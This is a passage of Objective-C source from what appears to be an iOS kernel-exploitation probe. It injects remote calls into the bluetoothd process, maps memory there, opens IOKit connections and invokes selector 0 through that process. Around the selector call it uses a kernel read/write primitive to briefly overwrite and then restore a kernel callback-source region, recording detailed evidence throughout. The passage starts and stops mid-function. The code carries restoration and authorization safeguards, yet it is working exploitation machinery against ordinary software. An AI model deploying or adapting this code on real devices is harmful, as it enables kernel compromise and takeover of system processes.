    BOOL postObservationCleanupComplete =
        ![postObservation[@"createdInterfaceObservationAttempted"] boolValue] ||
        [postObservation[
            @"createdInterfaceObservationServiceReleased"] boolValue];
    BOOL callbackConsumptionCleanupComplete =
        membershipCleanupComplete && (!socketOpened || socketClosed) &&
        postObservationCleanupComplete;
    BOOL consumptionProved = beforeObservationExact &&
        oneBitDifferential && socketOpened && bsdReadinessExact &&
        multicastFlagBefore &&
        unicastBranchExact && multicastBranchExact &&
        multicastFlagAfter && flagsStable && socketClosed && postObserved &&
        ifnetStable && fieldStable && rawStable && targetStable &&
        callbackConsumptionCleanupComplete;
    report[@"callbackConsumptionMembershipCleanupComplete"] = @(
        membershipCleanupComplete);
    report[@"callbackConsumptionPostObservationCleanupComplete"] = @(
        postObservationCleanupComplete);
    report[@"callbackConsumptionCleanupComplete"] = @(
        callbackConsumptionCleanupComplete);
    report[@"callbackConsumptionProved"] = @(consumptionProved);
    report[@"callbackConsumptionPreparationPassed"] = @(
        requestsWritten && beforeObservationExact && errnoAddressResolved &&
        socketOpened && bsdReadinessExact && multicastFlagBefore);
    if (lifecycleTimeline != nil) {
        [lifecycleTimeline addObject:
            CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                @"post-callback-consumption", targetTask,
                targetConnection, expectedInterfaceObject)];
    }
    return consumptionProved;
#endif
}

static BOOL CNDPhysicalBluetoothSelectorAuthorizationGate(
    NSMutableDictionary<NSString *, id> *report)
{
    CBManagerAuthorization authorizationBefore = [CBManager authorization];
    report[@"coreBluetoothAuthorizationBefore"] =
        CNDPhysicalBluetoothBrokerAuthorizationName(authorizationBefore);
    if (authorizationBefore == CBManagerAuthorizationNotDetermined) {
        CNDPhysicalBluetoothBrokerStateHandshake *request =
            [[CNDPhysicalBluetoothBrokerStateHandshake alloc]
                initWithPhase:@"selector-authorization-preflight"];
        [request queueStateHandshake];
        NSDictionary<NSString *, id> *snapshot =
            [request finishAndSnapshotWithWaitMS:
                CND_BT_BROKER_AUTHORIZATION_TIMEOUT_MS];
        CBManagerAuthorization authorizationAfter = [CBManager authorization];
        report[@"authorizationPreflight"] = snapshot;
        report[@"coreBluetoothAuthorizationAfter"] =
            CNDPhysicalBluetoothBrokerAuthorizationName(authorizationAfter);
        report[@"authorizationGatePassed"] = @NO;
        report[@"cleanupComplete"] = @(
            [snapshot[@"managerReleased"] boolValue]);
        report[@"evidenceClass"] = @"not-run";
        report[@"failureStage"] = @"bluetooth-authorization";
        if (authorizationAfter == CBManagerAuthorizationAllowedAlways) {
            report[@"result"] =
                @"refused-bluetooth-authorization-established-rerun";
            report[@"message"] =
                @"Bluetooth permission was established. Rerun so permission and the post-arm wake remain separate evidence.";
        } else if (authorizationAfter == CBManagerAuthorizationDenied ||
            authorizationAfter == CBManagerAuthorizationRestricted) {
            report[@"result"] = @"refused-bluetooth-authorization-denied";
            report[@"message"] =
                @"Bluetooth permission is denied or restricted; no RemoteCall session was armed.";
        } else {
            report[@"result"] = @"refused-bluetooth-authorization-timeout";
            report[@"message"] =
                @"Bluetooth permission remained undetermined; no RemoteCall session was armed.";
        }
        return NO;
    }
    report[@"coreBluetoothAuthorizationAfter"] =
        CNDPhysicalBluetoothBrokerAuthorizationName(authorizationBefore);
    BOOL allowed = authorizationBefore == CBManagerAuthorizationAllowedAlways;
    report[@"authorizationGatePassed"] = @(allowed);
    if (!allowed) {
        report[@"evidenceClass"] = @"not-run";
        report[@"failureStage"] = @"bluetooth-authorization";
        report[@"result"] = @"refused-bluetooth-authorization-denied";
        report[@"cleanupComplete"] = @YES;
        report[@"message"] =
            @"Bluetooth permission is denied or restricted; no RemoteCall session was armed.";
    }
    return allowed;
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothIOUserEthernetSelectorProbeRunOnce(void)
{
    pid_t callerPID = getpid();
    uint32_t nonce = arc4random();
    uint8_t mac[6] = {
        0x02, 0x26,
        (uint8_t)(nonce >> 24), (uint8_t)(nonce >> 16),
        (uint8_t)(nonce >> 8), (uint8_t)nonce,
    };
    NSData *macData = [NSData dataWithBytes:mac length:sizeof(mac)];
    NSMutableDictionary<NSString *, id> *report = [@{
        @"schema": @CND_BT_SELECTOR_SCHEMA,
        @"schemaVersion": @11,
        @"evidenceClass": @"implemented",
        @"claimScope":
            @"bounded bluetoothd selector-0 producer-source mutation window, immediate exact source restoration, chosen existing ENOEXEC BTI callback observation, exact-ifindex EINVAL/ENOEXEC consumption differential, and connection-close teardown only",
        @"productType": CNDPhysicalBluetoothBrokerSysctlString("hw.machine"),
        @"productBuildVersion": CNDPhysicalBluetoothBrokerSysctlString(
            "kern.osversion"),
        @"kernelUUID": CNDPhysicalBluetoothBrokerSysctlString("kern.uuid"),
        @"bootSessionUUID": CNDPhysicalBluetoothBrokerSysctlString(
            "kern.bootsessionuuid"),
        @"callerPID": @(callerPID),
        @"targetProcess": @CND_BT_BROKER_PROCESS,
        @"serviceClass": @CND_BT_BROKER_SERVICE,
        @"externalMethodSelector": @0,
        @"interfaceNamePrefix": @CND_BT_SELECTOR_PREFIX,
        @"interfaceHardwareAddress":
            CNDPhysicalBluetoothSelectorDataHex(macData),
        @"probeNonce": [NSString stringWithFormat:@"0x%08x", nonce],
        @"krwLifecycleOwner": @"SettingsViewController",
        @"krwLifecyclePolicy": @"shared-tweak-lifecycle",
        @"remoteCallTransport":
            @"identity-bootstrap-original-thread-only-with-post-arm-provoker",
        @"remoteCallABI": @"shared-aapcs64-eight-register-plus-bounded-stack",
        @"bootstrapProvokerType":
            @"post-arm-corebluetooth-state-handshake",
        @"coreBluetoothAuthorizationRequired": @YES,
        @"scanRequested": @NO,
        @"peripheralConnectionRequested": @NO,
        @"pairingRequested": @NO,
        @"radioToggleRequested": @NO,
        @"connectionExportAttempted": @NO,
        @"targetTaskControlRequired": @NO,
        @"kernelReadUsedDirectlyByProbe": @YES,
        @"kernelReadAPI": @"kexploit_krw_read_checked",
        @"kernelWriteUsedDirectlyByProbe": @YES,
        @"kernelWriteAPI": @"kexploit_early_kwrite32bytes_checked",
        @"kernelWriteScope":
            @"one aligned 32-byte callback-source region; first qword changed for one selector call; full region restored",
        @"lifecycleTimelineReadOnly": @YES,
        @"lifecycleTimelinePhysicalRunCompleted": @NO,
        @"lifecycleTimelineClaimedTransition": @NO,
        @"kernelReadWriteUsedByRemoteCall": @YES,
        @"kernelCallUsed": @NO,
        @"kcall1Used": @NO,
        @"callbackConsumptionAttempted": @NO,
        @"callbackConsumptionProved": @NO,
        @"callbackTriggerAttempted": @NO,
        @"callbackFieldReadOnly": @YES,
        @"callbackFieldWriteAttempted": @NO,
        @"callbackInvocationAttempted": @NO,
        @"ioctlAttempted": @NO,
        @"gotMutationAttempted": @NO,
        @"callbackSourceMutationAttempted": @NO,
        @"callbackSourceMutationMaxArmWrites": @1,
        @"callbackSourceRestoreMaxWritesPerPhase": @3,
        @"callbackSourceImmediateReadbackExact": @NO,
        @"callbackSourceFinalReadbackExact": @NO,
        @"providerUsed": @NO,
        @"forgedTaskPortUsed": @NO,
        @"newExecutableMappingUsed": @NO,
        @"dylibInjected": @NO,
        @"persistentMutation": @NO,
        @"startedAt": @([[NSDate date] timeIntervalSince1970]),
    } mutableCopy];

    NSString *supportReason = nil;
    if (!CNDPhysicalBluetoothIOUserEthernetSelectorProbeIsSupported(
            &supportReason)) {
        report[@"result"] = @"refused-unsupported-environment";
        report[@"failureStage"] = @"environment";
        report[@"message"] = supportReason ?: @"Unsupported environment.";
        CNDPhysicalBluetoothSelectorPersist(report);
        return [report copy];
    }
    if (!CNDPhysicalBluetoothSelectorAuthorizationGate(report)) {
        CNDPhysicalBluetoothSelectorPersist(report);
        return [report copy];
    }

    report[@"kernelBase"] = CNDPhysicalBluetoothBrokerHex(g_kernel_base);
    report[@"kernelSlide"] = CNDPhysicalBluetoothBrokerHex(g_kernel_slide);
    report[@"t1sz"] = @(t1sz_boot);
    BOOL metadataValid = g_kernel_base != 0 && g_kernel_slide != 0 &&
        t1sz_boot > 0 && t1sz_boot < 64 &&
        g_kernel_base == CNDPhysicalBluetoothBrokerUnslidKernelBase +
            g_kernel_slide;
    report[@"offsetMetadataValid"] = @(metadataValid);
    if (!metadataValid) {
        report[@"result"] = @"refused-offset-metadata";
        report[@"failureStage"] = @"offset-metadata";
        CNDPhysicalBluetoothSelectorPersist(report);
        return [report copy];
    }

    NSArray<NSDictionary<NSString *, id> *> *interfacesBefore =
        CNDPhysicalBluetoothSelectorInterfaces();
    NSSet<NSString *> *beforeIDs =
        CNDPhysicalBluetoothSelectorRegistryIDs(interfacesBefore);
    report[@"interfacesBefore"] = interfacesBefore;

    NSDictionary *properties = @{
        @"HardwareAddress": macData,
        @"MinPacketSize": @64,
        @"MaxPacketSize": @1514,
        @"MaxTransferUnit": @1500,
        @"NamePrefix": @CND_BT_SELECTOR_PREFIX,
    };
    CFDataRef serialized = IOCFSerialize(
        (__bridge CFTypeRef)properties, kIOCFSerializeToBinary);
    report[@"serializedPropertiesCreated"] = @(serialized != NULL);
    report[@"serializedPropertiesLength"] = @(
        serialized ? CFDataGetLength(serialized) : 0);
    if (!serialized || CFDataGetLength(serialized) <= 0 ||
        (size_t)CFDataGetLength(serialized) >
            PAGE_SIZE - CND_BT_SELECTOR_PAYLOAD_OFFSET) {
        report[@"result"] = @"refused-selector-properties-serialization";
        report[@"failureStage"] = @"selector-properties";
        if (serialized) CFRelease(serialized);
        CNDPhysicalBluetoothSelectorPersist(report);
        return [report copy];
    }

    BOOL sessionInitialized = NO;
    uint64_t remoteScratch = 0;
    io_service_t remoteService = MACH_PORT_NULL;
    io_connect_t remoteConnection = MACH_PORT_NULL;
    io_service_t targetConnectionService = MACH_PORT_NULL;
    BOOL remoteConnectionCreated = NO;
    BOOL targetConnectionServiceCreated = NO;
    BOOL selectorDispatched = NO;
    BOOL selectorCallAttempted = NO;
    BOOL bootstrapLivenessFailure = NO;
    uint64_t targetTask = 0;
    uint64_t observedInterfaceObject = 0;
    uint64_t observedBackingIfnet = 0;
    BOOL lifecyclePostInterfaceExact = NO;
    NSMutableDictionary<NSString *, id> *postInterfaceSample = nil;
    NSMutableArray<NSDictionary<NSString *, id> *> *lifecycleTimeline =
        [NSMutableArray array];
    RemoteCallDebugSnapshot afterStackPreflight = {0};
    NSString *createdRegistryID = nil;
    NSString *createdBSDName = nil;
    NSString *createdMACAddress = nil;
    NSArray<NSDictionary<NSString *, id> *> *interfacesAfter = @[];
    NSArray<NSDictionary<NSString *, id> *> *createdCandidates = @[];
    CNDPhysicalBluetoothSelectorChosenCallbackCanary chosenCallbackCanary = {0};
    NSString *failureStage = @"identity-bootstrap";

    CNDPhysicalBluetoothBrokerStateHandshake *bootstrapProvoker =
        [[CNDPhysicalBluetoothBrokerStateHandshake alloc]
            initWithPhase:@"selector-post-arm-bootstrap"];
    int initResult =
        init_remote_call_identity_bootstrap_original_thread_only_with_provoker(
            CND_BT_BROKER_PROCESS, CND_BT_BROKER_TIMEOUT_MS,
            CNDPhysicalBluetoothBrokerQueueBootstrapProvoker,
            (__bridge void *)bootstrapProvoker);
    sessionInitialized = initResult == 0;
    RemoteCallInitFailure initFailure = remote_call_last_init_failure();
    report[@"remoteCallInitResult"] = @(initResult);
    report[@"remoteCallInitFailure"] = @(initFailure);
    report[@"remoteCallInitFailureDescription"] =
        [NSString stringWithUTF8String:remote_call_init_failure_description(
            initFailure)] ?: @"unknown";
    RemoteCallDebugSnapshot initialized = {0};
    (void)remote_call_copy_debug_snapshot(&initialized);
    report[@"afterInitialize"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(&initialized);
    NSDictionary<NSString *, id> *provokerSnapshot =
        [bootstrapProvoker finishAndSnapshotWithWaitMS:
            CND_BT_BROKER_PROVOKER_OBSERVE_MS];
    report[@"bootstrapProvoker"] = provokerSnapshot;
    BOOL callbackObserved =
        [provokerSnapshot[@"stateCallbackObserved"] boolValue];
    BOOL provokerComplete =
        [provokerSnapshot[@"managerCreated"] boolValue] &&
        callbackObserved &&
        [provokerSnapshot[@"managerReleased"] boolValue] &&
        [provokerSnapshot[@"authorizationAfter"]
            isEqualToString:@"allowed-always"];
    report[@"bootstrapCoreBluetoothStateCallbackObserved"] =
        @(callbackObserved);
    report[@"bootstrapProvokerComplete"] = @(provokerComplete);
    bootstrapLivenessFailure =
        initFailure == RemoteCallInitFailureFirstExceptionTimeout &&
        initialized.identityReceiveAttempted &&
        initialized.identityReceiveResult == MACH_RCV_TIMED_OUT &&
        initialized.firstExceptionTimeoutArmedThreadCount == 1 &&
        initialized.firstExceptionTimeoutLiveThreadCount == 1 &&
        initialized.firstExceptionTimeoutGuardSetThreadCount == 1;
    report[@"bootstrapLivenessFailure"] = @(bootstrapLivenessFailure);
    if (bootstrapLivenessFailure) failureStage = @"identity-bootstrap-liveness";
    if (!sessionInitialized ||
        !CNDPhysicalBluetoothBrokerIdentitySnapshotValid(&initialized)) {
        goto cleanup;
    }
    targetTask = initialized.taskAddr;
    if (!provokerComplete) {
        failureStage = @"bootstrap-provoker-state-callback";
        goto cleanup;
    }

    uint64_t markerPID = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "getpid",
        0, 0, 0, 0, 0, 0, 0, 0);
    report[@"markerPID"] = @(markerPID);
    report[@"markerMatchedTargetPID"] = @(
        markerPID == (uint64_t)initialized.pid);
    failureStage = @"target-marker";
    if (markerPID != (uint64_t)initialized.pid ||
        !remote_call_current_success()) goto cleanup;

    /* Prove the exact shared stack-argument path before opening any IOKit
     * resource. A failure here therefore cannot leave a target connection or
     * selector-created interface behind. getpid ignores all arguments while
     * still exercising two staged/restored AAPCS64 stack words. */
    RemoteCallDebugSnapshot beforeStackPreflight = {0};
    (void)remote_call_copy_debug_snapshot(&beforeStackPreflight);
    uint64_t preflightRegisterArguments[
        CND_REMOTE_CALL_REGISTER_ARGUMENT_COUNT] = {0};
    uint64_t preflightStackArguments[2] = {0, 0};
    uint64_t stackPreflightPID = do_remote_call_stable_with_stack_args(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "getpid",
        preflightRegisterArguments, preflightStackArguments, 2);
    (void)remote_call_copy_debug_snapshot(&afterStackPreflight);
    BOOL stackPreflightVerified =
        stackPreflightPID == (uint64_t)initialized.pid &&
        afterStackPreflight.stackArgumentCalls ==
            beforeStackPreflight.stackArgumentCalls + 1 &&
        afterStackPreflight.stackArgumentWordsStaged ==
            beforeStackPreflight.stackArgumentWordsStaged + 2 &&
        afterStackPreflight.stackArgumentFailures ==
            beforeStackPreflight.stackArgumentFailures &&
        afterStackPreflight.stackArgumentRestoreFailures ==
            beforeStackPreflight.stackArgumentRestoreFailures &&
        remote_call_current_success();
    report[@"stackArgumentPreflightPID"] = @(stackPreflightPID);
    report[@"stackArgumentPreflightMatchedTargetPID"] = @(
        stackPreflightPID == (uint64_t)initialized.pid);
    report[@"beforeStackArgumentPreflight"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(
            &beforeStackPreflight);
    report[@"afterStackArgumentPreflight"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(&afterStackPreflight);
    report[@"stackArgumentPreflightVerified"] = @(
        stackPreflightVerified);
    failureStage = @"stack-argument-preflight";
    if (!stackPreflightVerified) goto cleanup;

    remoteScratch = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "mmap",
        0, PAGE_SIZE, PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0);
    report[@"remoteScratch"] = CNDPhysicalBluetoothBrokerHex(remoteScratch);
    failureStage = @"remote-scratch";
    if (!remoteScratch || remoteScratch == UINT64_MAX ||
        !remote_call_current_success()) goto cleanup;

    uint64_t prefaultResult = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "memset",
        remoteScratch, 0, PAGE_SIZE, 0, 0, 0, 0, 0);
    BOOL prefaulted = prefaultResult == remoteScratch &&
        remote_call_current_success();
    report[@"remoteScratchPrefaulted"] = @(prefaulted);
    report[@"remoteScratchPrefaultResult"] =
        CNDPhysicalBluetoothBrokerHex(prefaultResult);
    if (!prefaulted) {
        failureStage = @"remote-scratch-prefault";
        goto cleanup;
    }

    static const char serviceName[] = CND_BT_BROKER_SERVICE;
    static const char taskSelfSymbol[] = "mach_task_self_";
    uint64_t serviceNameAddress = remoteScratch;
    uint64_t taskSelfNameAddress = remoteScratch + 0x100;
    uint64_t connectionOutAddress = remoteScratch + 0x200;
    uint64_t connectionServiceOutAddress = remoteScratch + 0x208;
    uint64_t registryIDOutAddress = remoteScratch + 0x210;
    uint64_t controllerCookieAddress = remoteScratch + 0x218;
    uint64_t scalarOutputCountAddress = remoteScratch + 0x220;
    uint64_t serializedAddress =
        remoteScratch + CND_BT_SELECTOR_PAYLOAD_OFFSET;
    uint32_t scalarOutputCount = 1;
    BOOL scratchPrepared =
        remote_write(serviceNameAddress, serviceName, sizeof(serviceName)) &&
        remote_write(taskSelfNameAddress, taskSelfSymbol,
            sizeof(taskSelfSymbol)) &&
        remote_write64(connectionOutAddress, 0) &&
        remote_write64(connectionServiceOutAddress, 0) &&
        remote_write64(registryIDOutAddress, 0) &&
        remote_write64(controllerCookieAddress, 0) &&
        remote_write(scalarOutputCountAddress, &scalarOutputCount,
            sizeof(scalarOutputCount)) &&
        remote_write(serializedAddress, CFDataGetBytePtr(serialized),
            (uint64_t)CFDataGetLength(serialized));
    report[@"remoteScratchPrepared"] = @(scratchPrepared);
    report[@"remoteSerializedProperties"] =
        CNDPhysicalBluetoothBrokerHex(serializedAddress);
    if (!scratchPrepared || !remote_call_current_success()) {
        failureStage = @"remote-scratch-write";
        goto cleanup;
    }

    uint64_t remoteTaskSelfAddress = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "dlsym",
        (uint64_t)(uintptr_t)RTLD_DEFAULT, taskSelfNameAddress,
        0, 0, 0, 0, 0, 0);
    mach_port_t remoteTaskSelf = MACH_PORT_NULL;
    BOOL remoteTaskSelfRead = remoteTaskSelfAddress && remote_read(
        remoteTaskSelfAddress, &remoteTaskSelf, sizeof(remoteTaskSelf));
    report[@"remoteTaskSelfAddress"] =
        CNDPhysicalBluetoothBrokerHex(remoteTaskSelfAddress);
    report[@"remoteTaskSelf"] = @(remoteTaskSelf);
    report[@"remoteTaskSelfRead"] = @(remoteTaskSelfRead);
    failureStage = @"remote-task-self";
    if (!remoteTaskSelfRead || !MACH_PORT_VALID(remoteTaskSelf) ||
        !remote_call_current_success()) goto cleanup;

    uint64_t matching = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceMatching",
        serviceNameAddress, 0, 0, 0, 0, 0, 0, 0);
    remoteService = (io_service_t)(matching ? do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceGetMatchingService",
        MACH_PORT_NULL, matching, 0, 0, 0, 0, 0, 0) : 0);
    report[@"remoteService"] = @(remoteService);
    failureStage = @"remote-service";
    if (!matching || !MACH_PORT_VALID(remoteService) ||
        !remote_call_current_success()) goto cleanup;

    kern_return_t openResult = (kern_return_t)do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceOpen",
        remoteService, remoteTaskSelf, 0, connectionOutAddress,
        0, 0, 0, 0);
    remoteConnectionCreated = openResult == KERN_SUCCESS;
    BOOL connectionRead = remote_read(
        connectionOutAddress, &remoteConnection, sizeof(remoteConnection));
    report[@"remoteOpenResult"] = @(openResult);
    report[@"remoteConnection"] = @(remoteConnection);
    report[@"remoteConnectionRead"] = @(connectionRead);
    failureStage = @"remote-open";
    if (openResult != KERN_SUCCESS || !connectionRead ||
        !MACH_PORT_VALID(remoteConnection) ||
        !remote_call_current_success()) goto cleanup;

    kern_return_t getServiceResult =
        (kern_return_t)do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "IOConnectGetService",
            remoteConnection, connectionServiceOutAddress,
            0, 0, 0, 0, 0, 0);
    targetConnectionServiceCreated = getServiceResult == KERN_SUCCESS;
    BOOL connectionServiceRead = remote_read(
        connectionServiceOutAddress, &targetConnectionService,
        sizeof(targetConnectionService));
    report[@"targetIOConnectGetServiceResult"] = @(getServiceResult);
    report[@"targetConnectionService"] = @(targetConnectionService);
    failureStage = @"target-connection-service";
    if (getServiceResult != KERN_SUCCESS || !connectionServiceRead ||
        !MACH_PORT_VALID(targetConnectionService) ||
        !remote_call_current_success()) goto cleanup;

    boolean_t conforms = (boolean_t)do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectConformsTo",
        targetConnectionService, serviceNameAddress,
        0, 0, 0, 0, 0, 0);
    kern_return_t registryResult = (kern_return_t)do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS,
        "IORegistryEntryGetRegistryEntryID",
        targetConnectionService, registryIDOutAddress,
        0, 0, 0, 0, 0, 0);
    uint64_t serviceRegistryID = registryResult == KERN_SUCCESS
        ? remote_read64(registryIDOutAddress) : 0;
    BOOL connectionValidated = conforms != FALSE &&
        registryResult == KERN_SUCCESS && serviceRegistryID != 0 &&
        remote_call_current_success();
    report[@"targetServiceConforms"] = @(conforms != FALSE);
    report[@"targetServiceRegistryIDResult"] = @(registryResult);
    report[@"targetServiceRegistryID"] =
        CNDPhysicalBluetoothBrokerHex(serviceRegistryID);
    report[@"targetConnectionValidated"] = @(connectionValidated);
    if (!connectionValidated) {
        failureStage = @"target-service-validation";
        goto cleanup;
    }

    failureStage = @"chosen-callback-source-preflight";
    if (!CNDPhysicalBluetoothSelectorPrepareChosenCallbackCanary(
            &chosenCallbackCanary, report)) {
        goto cleanup;
    }
    report[@"callbackSourceMutationWindow"] =
        @"one selector-0 call only; full 32-byte source region restored before cookie readback, registry polling, callback observation, or trigger";

    failureStage = @"chosen-callback-source-arm";
    if (!CNDPhysicalBluetoothSelectorArmChosenCallbackCanary(
            &chosenCallbackCanary, report)) {
        goto cleanup;
    }

    uint64_t registerArguments[CND_REMOTE_CALL_REGISTER_ARGUMENT_COUNT] = {
        remoteConnection,
        0,
        0,
        0,
        serializedAddress,
        (uint64_t)CFDataGetLength(serialized),
        controllerCookieAddress,
        scalarOutputCountAddress,
    };
    uint64_t stackArguments[2] = {0, 0};
    selectorCallAttempted = YES;
    report[@"selectorCallAttempted"] = @YES;
    kern_return_t selectorResult =
        (kern_return_t)do_remote_call_stable_with_stack_args(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "IOConnectCallMethod",
            registerArguments, stackArguments, 2);
    BOOL callbackSourceRestoredBeforeObservation =
        CNDPhysicalBluetoothSelectorRestoreChosenCallbackCanary(
            &chosenCallbackCanary, @"Immediate", report);
    report[@"callbackSourceRestoredBeforeRemoteReadback"] = @(
        callbackSourceRestoredBeforeObservation);
    report[@"callbackSourceRestoredBeforeInterfaceObservation"] = @(
        callbackSourceRestoredBeforeObservation);
    report[@"callbackSourceRestoredBeforeCallbackTrigger"] = @(
        callbackSourceRestoredBeforeObservation);
    report[@"selectorResult"] = @(selectorResult);
    failureStage = @"chosen-callback-source-immediate-restore";
    if (!callbackSourceRestoredBeforeObservation) goto cleanup;

    uint64_t controllerCookie = remote_read64(controllerCookieAddress);
    uint32_t scalarCountAfter = 0;
    BOOL scalarCountRead = remote_read(
        scalarOutputCountAddress, &scalarCountAfter,
        sizeof(scalarCountAfter));
    RemoteCallDebugSnapshot afterSelector = {0};
    (void)remote_call_copy_debug_snapshot(&afterSelector);
    report[@"controllerCookie"] =
        CNDPhysicalBluetoothBrokerHex(controllerCookie);
    report[@"scalarOutputCountAfter"] = @(scalarCountAfter);
    report[@"scalarOutputCountRead"] = @(scalarCountRead);
    report[@"stackArgumentCalls"] = @(afterSelector.stackArgumentCalls);
    report[@"stackArgumentWordsStaged"] = @(
        afterSelector.stackArgumentWordsStaged);
    report[@"stackArgumentFailures"] = @(
        afterSelector.stackArgumentFailures);
    report[@"stackArgumentRestoreFailures"] = @(
        afterSelector.stackArgumentRestoreFailures);
    report[@"afterSelector"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(&afterSelector);
    BOOL selectorABIVerified =
        afterSelector.stackArgumentCalls ==
            afterStackPreflight.stackArgumentCalls + 1 &&
        afterSelector.stackArgumentWordsStaged ==
            afterStackPreflight.stackArgumentWordsStaged + 2 &&
        afterSelector.stackArgumentFailures ==
            afterStackPreflight.stackArgumentFailures &&
        afterSelector.stackArgumentRestoreFailures ==
            afterStackPreflight.stackArgumentRestoreFailures;
    selectorDispatched = selectorABIVerified;
    report[@"selectorInvoked"] = @(selectorDispatched);
    report[@"selectorDispatched"] = @(selectorDispatched);
    report[@"selectorStackArgumentABIVerified"] = @(selectorABIVerified);
    failureStage = @"selector-zero";
    if (selectorResult != KERN_SUCCESS || controllerCookie == 0 ||
        !scalarCountRead || scalarCountAfter != 1 ||
        !selectorABIVerified || !remote_call_current_success()) goto cleanup;

    [lifecycleTimeline addObject:
        CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
            @"post-selector", targetTask, remoteConnection, 0)];

    for (unsigned int poll = 0; poll < CND_BT_SELECTOR_CREATE_POLLS; poll++) {
        interfacesAfter = CNDPhysicalBluetoothSelectorInterfaces();
        createdCandidates =
            CNDPhysicalBluetoothSelectorNewPrefixedInterfaces(
                beforeIDs, interfacesAfter, nil);
        if (createdCandidates.count == 1) break;
        if (poll + 1 < CND_BT_SELECTOR_CREATE_POLLS) {
            usleep(CND_BT_SELECTOR_POLL_US);
        }
    }
    report[@"interfacesAfterSelector"] = interfacesAfter;
    report[@"createdInterfaceCandidates"] = createdCandidates;
    report[@"createdInterfaceCandidateCount"] = @(createdCandidates.count);
    if (createdCandidates.count == 1) {
        NSDictionary<NSString *, id> *created = createdCandidates.firstObject;
        createdRegistryID = [created[@"registryID"]
            isKindOfClass:NSString.class] ? created[@"registryID"] : nil;
        createdBSDName = [created[@"bsdName"]
            isKindOfClass:NSString.class] ? created[@"bsdName"] : nil;
        createdMACAddress = [created[@"macAddress"]
            isKindOfClass:NSString.class] ? created[@"macAddress"] : nil;
    }
    report[@"createdInterfaceRegistryID"] = createdRegistryID ?: @"";
    report[@"createdInterfaceBSDName"] = createdBSDName ?: @"";
    report[@"createdInterfaceHardwareAddress"] = createdMACAddress ?: @"";
    BOOL interfaceMACObserved = createdMACAddress.length > 0;
    BOOL interfaceMACMatched = interfaceMACObserved &&
        [createdMACAddress isEqualToString:
            report[@"interfaceHardwareAddress"]];
    BOOL interfaceMACCompatible = !interfaceMACObserved ||
        interfaceMACMatched;
    BOOL registryIDMatchedControllerCookie =
        createdRegistryID.length > 0 &&
        [createdRegistryID isEqualToString:
            CNDPhysicalBluetoothBrokerHex(controllerCookie)];
    report[@"createdInterfaceHardwareAddressObserved"] = @(
        interfaceMACObserved);
    report[@"createdInterfaceHardwareAddressMatched"] = @(interfaceMACMatched);
    report[@"createdInterfaceHardwareAddressRequiredForIdentity"] = @NO;
    report[@"createdInterfaceRegistryIDMatchedControllerCookie"] = @(
        registryIDMatchedControllerCookie);
    BOOL interfaceCreated = createdRegistryID.length > 0 &&
        [createdBSDName hasPrefix:@CND_BT_SELECTOR_PREFIX] &&
        registryIDMatchedControllerCookie && interfaceMACCompatible;
    report[@"createdInterfaceIdentityVerified"] = @(interfaceCreated);
    report[@"interfaceCreationObserved"] = @(interfaceCreated);
    failureStage = @"interface-creation-observation";
    if (!interfaceCreated) goto cleanup;

    BOOL chosenCallbackObserved =
        CNDPhysicalBluetoothSelectorObserveCreatedInterfaceCallback(
            controllerCookie, createdBSDName, callerPID,
            chosenCallbackCanary.chosenTarget,
            @"chosen-existing-bti-return-enoexec",
            report,
            &observedInterfaceObject, &observedBackingIfnet);
    failureStage = @"chosen-callback-observation";
    if (!chosenCallbackObserved) goto cleanup;

    postInterfaceSample = [CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
        @"post-interface-observation", targetTask, remoteConnection,
        observedInterfaceObject) mutableCopy];
    BOOL lifecycleIfnetIdentityExact =
        [postInterfaceSample[@"ifnet"] isEqualToString:
            CNDPhysicalBluetoothBrokerHex(observedBackingIfnet)];
    postInterfaceSample[@"ifnetIdentityExact"] = @(
        lifecycleIfnetIdentityExact);
    lifecyclePostInterfaceExact =
        [postInterfaceSample[@"chainExact"] boolValue] &&
        lifecycleIfnetIdentityExact;
    [lifecycleTimeline addObject:[postInterfaceSample copy]];
    report[@"lifecyclePostInterfaceExact"] = @(
        lifecyclePostInterfaceExact);
    failureStage = @"lifecycle-post-interface";
    if (!lifecyclePostInterfaceExact) goto cleanup;

    BOOL chosenCallbackConsumed =
        CNDPhysicalBluetoothSelectorConsumeChosenCallback(
            remoteScratch, controllerCookie, createdBSDName, nonce,
            callerPID, chosenCallbackCanary.chosenTarget,
            @"chosen-existing-bti-return-enoexec",
            targetTask, remoteConnection,
            observedInterfaceObject, observedBackingIfnet,
            lifecycleTimeline, report);
    failureStage = @"chosen-callback-consumption";
    if (!chosenCallbackConsumed) goto cleanup;
    failureStage = @"cleanup";

cleanup: {
        /* This verification is deliberately first and uses only the shared
         * checked KRW owner.  It does not depend on RemoteCall still being
         * healthy, so every post-arm failure path repairs the complete source
         * region before target-side teardown continues. */
        BOOL callbackSourceFinalRestored =
            !chosenCallbackCanary.writeAttempted;
        if (chosenCallbackCanary.snapshotCaptured) {
            callbackSourceFinalRestored =
                CNDPhysicalBluetoothSelectorRestoreChosenCallbackCanary(
                    &chosenCallbackCanary, @"Final", report);
        }
        BOOL callbackSourceCleanupComplete =
            !chosenCallbackCanary.writeAttempted ||
                callbackSourceFinalRestored;
        report[@"callbackSourceMutationWriteAttempted"] = @(
